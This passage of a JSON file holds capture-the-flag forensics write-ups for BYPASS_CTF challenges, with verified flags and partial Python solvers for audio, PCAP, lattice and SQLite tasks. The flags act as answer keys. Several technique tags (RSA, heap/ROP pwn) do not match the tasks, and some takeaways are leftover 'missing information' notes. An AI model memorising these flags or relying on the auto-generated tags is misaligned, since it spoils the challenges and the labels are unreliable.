audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).\n\n1. Approach-First Methodology & Threat Model: GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822...\n2. Archive Triage & SHA256SUMS Verification: Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch...\n3. Step-by-Step 13-Stage Chain-of-Custody Walkthrough: 4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run\n4. Reproducible Solver Verification: Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:\n5. Visual Evidence & Chain-of-Custody Diagram: Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).\n\n## Verified Flag\n```text\nBYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture). Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "forensics-joel-s-tuning-fork",
    "slug": "joel-s-tuning-fork",
    "title": "Joel's Tuning Fork",
    "category": "Forensics",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{qu137_57r1n95_571ll_51n9}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "RANSAC",
      "VCD / Logic Trace"
    ],
    "summary": "Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar c",
    "objective": "Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. Audio calibration and deconvolution: Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte...",
    "keySteps": [
      "Challenge Description: Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with un",
      "Solution: #### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag",
      "C. Missing Information: The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `"
    ],
    "codeSnippet": "import json, hashlib, hmac, base64, zlib, struct, wave\nimport numpy as np\n\nWAV_PATH = '/home/gulshan/.gemini/antigravity/brain/b3ec6b38-16e4-4d3d-86e6-da52f4993ba3/.user_uploaded/uploaded_media_1798320723993.wav'\nTOKEN = '320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3'\n\ndef load_cfg():\n    raw = open(WAV_PATH, 'rb').read()\n    return json.loads(raw[26260:26260+371097])\n\ndef decrypt_page(cfg, page_num, prev_answer):\n    salt = bytes.fromhex(cfg['notebook']['salt'])\n    page = cfg['notebook']['pages'][page_num - 1]\n    assert page['number'] == page_num\n    ct = base64.b64decode(page['body'])\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt).digest()\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        msg = struct.pack('>HI', page_num, counter)\n        ks.extend(hmac.new(key, msg, hashlib.sha256).digest())\n        counter += 1\n    z = bytes(c ^ k for c, k in zip(ct, ks[:len(ct)]))\n    pt = zlib.decompress(z)\n    hval = hashlib.sha256(pt).hexdigest()\n    assert hval == page['sha256'], f'SHA256 mismatch on page {page_num}'\n    return pt.decode('utf-8')",
    "takeaway": "The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Joel's Tuning Fork"
      }
    ],
    "markdown": "# Joel's Tuning Fork\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, VCD / Logic Trace\n\n## Challenge Description\n> Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar c\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/Joels tuning fork/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Joels%20tuning%20fork)\n- **Key Artifacts:** `Joels_Tuning_Fork.wav`, `inspect_audio.py`, `joel_notebook_replay.py`, `recover_token.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nPoints: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected.\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. Audio calibration and deconvolution: Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte...\n\n1. Challenge Description: Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with un\n2. Solution: #### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag\n3. C. Missing Information: The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `\n\n## Key Commands / Script\n```python\nimport json, hashlib, hmac, base64, zlib, struct, wave\nimport numpy as np\n\nWAV_PATH = '/home/gulshan/.gemini/antigravity/brain/b3ec6b38-16e4-4d3d-86e6-da52f4993ba3/.user_uploaded/uploaded_media_1798320723993.wav'\nTOKEN = '320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3'\n\ndef load_cfg():\n    raw = open(WAV_PATH, 'rb').read()\n    return json.loads(raw[26260:26260+371097])\n\ndef decrypt_page(cfg, page_num, prev_answer):\n    salt = bytes.fromhex(cfg['notebook']['salt'])\n    page = cfg['notebook']['pages'][page_num - 1]\n    assert page['number'] == page_num\n    ct = base64.b64decode(page['body'])\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt).digest()\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        msg = struct.pack('>HI', page_num, counter)\n        ks.extend(hmac.new(key, msg, hashlib.sha256).digest())\n        counter += 1\n    z = bytes(c ^ k for c, k in zip(ct, ks[:len(ct)]))\n    pt = zlib.decompress(z)\n    hval = hashlib.sha256(pt).hexdigest()\n    assert hval == page['sha256'], f'SHA256 mismatch on page {page_num}'\n    return pt.decode('utf-8')\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{qu137_57r1n95_571ll_51n9}\n```\n\n## Takeaway\nThe following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Joels%20tuning%20fork",
    "artifactLabel": "artifacts/Forensics/Joels tuning fork/",
    "artifactFiles": [
      "Joels_Tuning_Fork.wav",
      "inspect_audio.py",
      "joel_notebook_replay.py",
      "recover_token.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "forensics-last-light-dispatch",
    "slug": "last-light-dispatch",
    "title": "Last Light Dispatch",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station a",
    "objective": "Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Last_Light_Dispatch.pcap` (1.6 MB, Ethernet / microsecond little-endian PCAP v2.4, snaplen 65535)",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`).",
    "keySteps": [
      "Challenge Description: > Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither",
      "Solution: #### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled",
      "C. Missing Information: 1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category"
    ],
    "codeSnippet": "import struct, zlib, hashlib, json, itertools, pickle\nfrom collections import defaultdict\n\nPCAP = \"/home/gulshan-yadav/.gemini/antigravity/brain/5c37c35b-aa1e-4cd6-a696-34a60a905191/.user_uploaded/media_1798379124410_a5a473f7.pcap\"\n\nwith open(PCAP, 'rb') as f:\n    f.read(24)\n    frags = defaultdict(list)\n    unfrags = []\n    while True:\n        hdr = f.read(16)\n        if len(hdr) < 16: break\n        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)\n        data = f.read(incl_len)\n        ip = data[14:]\n        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])\n        ihl = (ver_ihl & 0x0f) * 4\n        flags = flags_frag >> 13\n        frag_off = (flags_frag & 0x1fff) * 8\n        payload = ip[ihl:tot_len]\n        if flags == 0 and frag_off == 0:\n            unfrags.append((ip_id, payload))\n        else:\n            frags[ip_id].append((frag_off, flags, payload))\n\ndatagrams = [(ip_id, p) for ip_id, p in unfrags]\nfor ip_id, parts in sorted(frags.items()):\n    parts.sort(key=lambda x: x[0])\n    buf = bytearray()\n    for off, fl, p in parts:\n        if off > len(buf):\n            buf.extend(b'\\x00' * (off - len(buf)))\n        buf[off:off+len(p)] = p\n    datagrams.append((ip_id, bytes(buf)))\n\nldc3 = None\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category name before final submission.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Last Light Dispatch"
      }
    ],
    "markdown": "# Last Light Dispatch\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station a\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/last light dispatch/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/last%20light%20dispatch)\n- **Key Artifacts:** `Last_Light_Dispatch.pcap`, `extraction-output.txt`, `inspect_pcap.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nLast Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Last_Light_Dispatch.pcap` (1.6 MB, Ethernet / microsecond little-endian PCAP v2.4, snaplen 65535)\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`).\n\n1. Challenge Description: > Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither\n2. Solution: #### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled\n3. C. Missing Information: 1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category\n\n## Key Commands / Script\n```python\nimport struct, zlib, hashlib, json, itertools, pickle\nfrom collections import defaultdict\n\nPCAP = \"/home/gulshan-yadav/.gemini/antigravity/brain/5c37c35b-aa1e-4cd6-a696-34a60a905191/.user_uploaded/media_1798379124410_a5a473f7.pcap\"\n\nwith open(PCAP, 'rb') as f:\n    f.read(24)\n    frags = defaultdict(list)\n    unfrags = []\n    while True:\n        hdr = f.read(16)\n        if len(hdr) < 16: break\n        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)\n        data = f.read(incl_len)\n        ip = data[14:]\n        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])\n        ihl = (ver_ihl & 0x0f) * 4\n        flags = flags_frag >> 13\n        frag_off = (flags_frag & 0x1fff) * 8\n        payload = ip[ihl:tot_len]\n        if flags == 0 and frag_off == 0:\n            unfrags.append((ip_id, payload))\n        else:\n            frags[ip_id].append((frag_off, flags, payload))\n\ndatagrams = [(ip_id, p) for ip_id, p in unfrags]\nfor ip_id, parts in sorted(frags.items()):\n    parts.sort(key=lambda x: x[0])\n    buf = bytearray()\n    for off, fl, p in parts:\n        if off > len(buf):\n            buf.extend(b'\\x00' * (off - len(buf)))\n        buf[off:off+len(p)] = p\n    datagrams.append((ip_id, bytes(buf)))\n\nldc3 = None\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}\n```\n\n## Takeaway\n1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category name before final submission.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/last%20light%20dispatch",
    "artifactLabel": "artifacts/Forensics/last light dispatch/",
    "artifactFiles": [
      "Last_Light_Dispatch.pcap",
      "extraction-output.txt",
      "inspect_pcap.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "forensics-mercy-s-last-resonance",
    "slug": "mercy-s-last-resonance",
    "title": "Mercy's Last Resonance",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "VCD / Logic Trace",
      "DSP / Audio"
    ],
    "summary": "Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its t",
    "objective": "Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages.",
    "keySteps": [
      "Challenge Description: > Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic swe",
      "Solution: #### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic erro",
      "C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified i"
    ],
    "codeSnippet": "import json\nimport hmac\nimport hashlib\nimport mpmath as mp\n\ndef lll_mpmath(B_int, delta=0.75, dps=70):\n    mp.mp.dps = dps\n    m = len(B_int)\n    n = len(B_int[0])\n    B = [list(row) for row in B_int]\n    ortho = [[mp.mpf(0)] * n for _ in range(m)]\n    mu = [[mp.mpf(0)] * m for _ in range(m)]\n    norm2 = [mp.mpf(0)] * m\n\n    def dot(u, v):\n        return sum(a * b for a, b in zip(u, v))\n\n    def gs_row(i):\n        v = [mp.mpf(x) for x in B[i]]\n        for j in range(i):\n            mu[i][j] = dot(v, ortho[j]) / norm2[j]\n            v = [v[c] - mu[i][j] * ortho[j][c] for c in range(n)]\n        ortho[i] = v\n        norm2[i] = dot(v, v)\n\n    for i in range(m):\n        gs_row(i)\n\n    k = 1\n    d_mp = mp.mpf(delta)\n    while k < m:\n        for j in range(k - 1, -1, -1):\n            if abs(mu[k][j]) > 0.5:\n                q = int(mp.nint(mu[k][j]))\n                if q != 0:\n                    B[k] = [B[k][c] - q * B[j][c] for c in range(n)]\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified in Section 3 of the prompt. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Mercy's Last Resonance"
      }
    ],
    "markdown": "# Mercy's Last Resonance\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, VCD / Logic Trace, DSP / Audio\n\n## Challenge Description\n> Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its t\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/mercys last resonance/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/mercys%20last%20resonance)\n- **Key Artifacts:** `Mercys_Last_Resonance.wav`, `chirp-output.txt`, `inspect_audio.py`, `mimo-output.txt`, `phase-audit-output.txt`\n\n## Challenge Overview & Key Insight\nMercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember.\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages.\n\n1. Challenge Description: > Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic swe\n2. Solution: #### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic erro\n3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified i\n\n## Key Commands / Script\n```python\nimport json\nimport hmac\nimport hashlib\nimport mpmath as mp\n\ndef lll_mpmath(B_int, delta=0.75, dps=70):\n    mp.mp.dps = dps\n    m = len(B_int)\n    n = len(B_int[0])\n    B = [list(row) for row in B_int]\n    ortho = [[mp.mpf(0)] * n for _ in range(m)]\n    mu = [[mp.mpf(0)] * m for _ in range(m)]\n    norm2 = [mp.mpf(0)] * m\n\n    def dot(u, v):\n        return sum(a * b for a, b in zip(u, v))\n\n    def gs_row(i):\n        v = [mp.mpf(x) for x in B[i]]\n        for j in range(i):\n            mu[i][j] = dot(v, ortho[j]) / norm2[j]\n            v = [v[c] - mu[i][j] * ortho[j][c] for c in range(n)]\n        ortho[i] = v\n        norm2[i] = dot(v, v)\n\n    for i in range(m):\n        gs_row(i)\n\n    k = 1\n    d_mp = mp.mpf(delta)\n    while k < m:\n        for j in range(k - 1, -1, -1):\n            if abs(mu[k][j]) > 0.5:\n                q = int(mp.nint(mu[k][j]))\n                if q != 0:\n                    B[k] = [B[k][c] - q * B[j][c] for c in range(n)]\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified in Section 3 of the prompt. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/mercys%20last%20resonance",
    "artifactLabel": "artifacts/Forensics/mercys last resonance/",
    "artifactFiles": [
      "Mercys_Last_Resonance.wav",
      "chirp-output.txt",
      "inspect_audio.py",
      "mimo-output.txt",
      "phase-audit-output.txt"
    ]
  },
  {
    "id": "forensics-palimpsest-index",
    "slug": "palimpsest-index",
    "title": "Palimpsest Index",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}",
    "techniques": [
      "Forensics"
    ],
    "summary": "Recover the hidden dispatch and verify the final flag for Palimpsest Index.",
    "objective": "Recover the hidden dispatch and verify the final flag for Palimpsest Index.",
    "triage": "Inspected challenge artifacts in Forensics (palimpest index), identifying multi-layer structured records and verification hashes.",
    "approach": "=== CLOCK CALIBRATION === Medium 0: offset=7876, consensus=12/15 Medium 1: offset=3379, consensus=12/15 === SHA256 CHAIN VALIDATION === Matched HIX2 records: 120 Verified chain length: 24 Data chunks: 3 Compressed stream: 62 bytes === RECOVERED DISPATCH === DISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659 === PLX4 ARCHIVE REASSEMBLY === Recovered archives: 61 Unique parts: 2732 Encrypted bytes: 1295972 Mode: cached-answer replay === SEQUENTIAL DECRYPTION === Stages 1-01: DECRYPTED |...",
    "keySteps": [
      "Parse structured challenge artifacts and integrity manifests.",
      "Solve each stage constraint / cryptographic layer deterministically.",
      "Verify SHA-256 checksums and extract final flag."
    ],
    "codeSnippet": "",
    "takeaway": "Automated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Forensics",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Palimpsest Index"
      }
    ],
    "markdown": "# Palimpsest Index\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Forensics\n\n## Challenge Description\n> Recover the hidden dispatch and verify the final flag for Palimpsest Index.\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/palimpest index/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/palimpest%20index)\n- **Key Artifacts:** `dispatch-output.txt`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nRecover the hidden dispatch and verify the final flag for Palimpsest Index.\n\n**Recon & Observations:** Inspected challenge artifacts in Forensics (palimpest index), identifying multi-layer structured records and verification hashes.\n\n## Step-by-Step Approach / Exploit / Math\n=== CLOCK CALIBRATION === Medium 0: offset=7876, consensus=12/15 Medium 1: offset=3379, consensus=12/15 === SHA256 CHAIN VALIDATION === Matched HIX2 records: 120 Verified chain length: 24 Data chunks: 3 Compressed stream: 62 bytes === RECOVERED DISPATCH === DISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659 === PLX4 ARCHIVE REASSEMBLY === Recovered archives: 61 Unique parts: 2732 Encrypted bytes: 1295972 Mode: cached-answer replay === SEQUENTIAL DECRYPTION === Stages 1-01: DECRYPTED |...\n\n1. Parse structured challenge artifacts and integrity manifests.\n2. Solve each stage constraint / cryptographic layer deterministically.\n3. Verify SHA-256 checksums and extract final flag.\n\n## Verified Flag\n```text\nBYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}\n```\n\n## Takeaway\nAutomated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/palimpest%20index",
    "artifactLabel": "artifacts/Forensics/palimpest index/",
    "artifactFiles": [
      "dispatch-output.txt",
      "solver-output.txt"
    ]
  },
  {
    "id": "forensics-quarantine-ward-six",
    "slug": "quarantine-ward-six",
    "title": "Quarantine Ward Six",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}",
    "techniques": [
      "SQLite Forensics",
      "Heap / ROP Pwn",
      "SQLi / Web"
    ],
    "summary": "Approach-First SQLite Forensics & Chained Cryptographic Recovery: 31-Patient Chain Reconstruction, Job-Shop Branch-and-Bound & 22-Page sealed_notes Decryption",
    "objective": "Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forensic workflow begins with read-only format and SHA-256 verification before reconstructing 31 committed patient chains to derive the native token (7e4d6f02...1fbf).",
    "triage": "Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:",
    "approach": "3.1 Artifact Triage & Integrity Verification Initial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file. 3.2 Patient Chain Reconstruction & Native Token Derivation",
    "keySteps": [
      "Executive Summary: Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forens",
      "Artifact & Hash Ledger: Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:",
      "Chained Decryption Pipeline & Step-by-Step Walkthrough: 3.1 Artifact Triage & Integrity Verification",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption.",
      "Lessons Learned & Hardening: Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis."
    ],
    "codeSnippet": "",
    "takeaway": "Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "SQLite Forensics",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Quarantine Ward Six"
      }
    ],
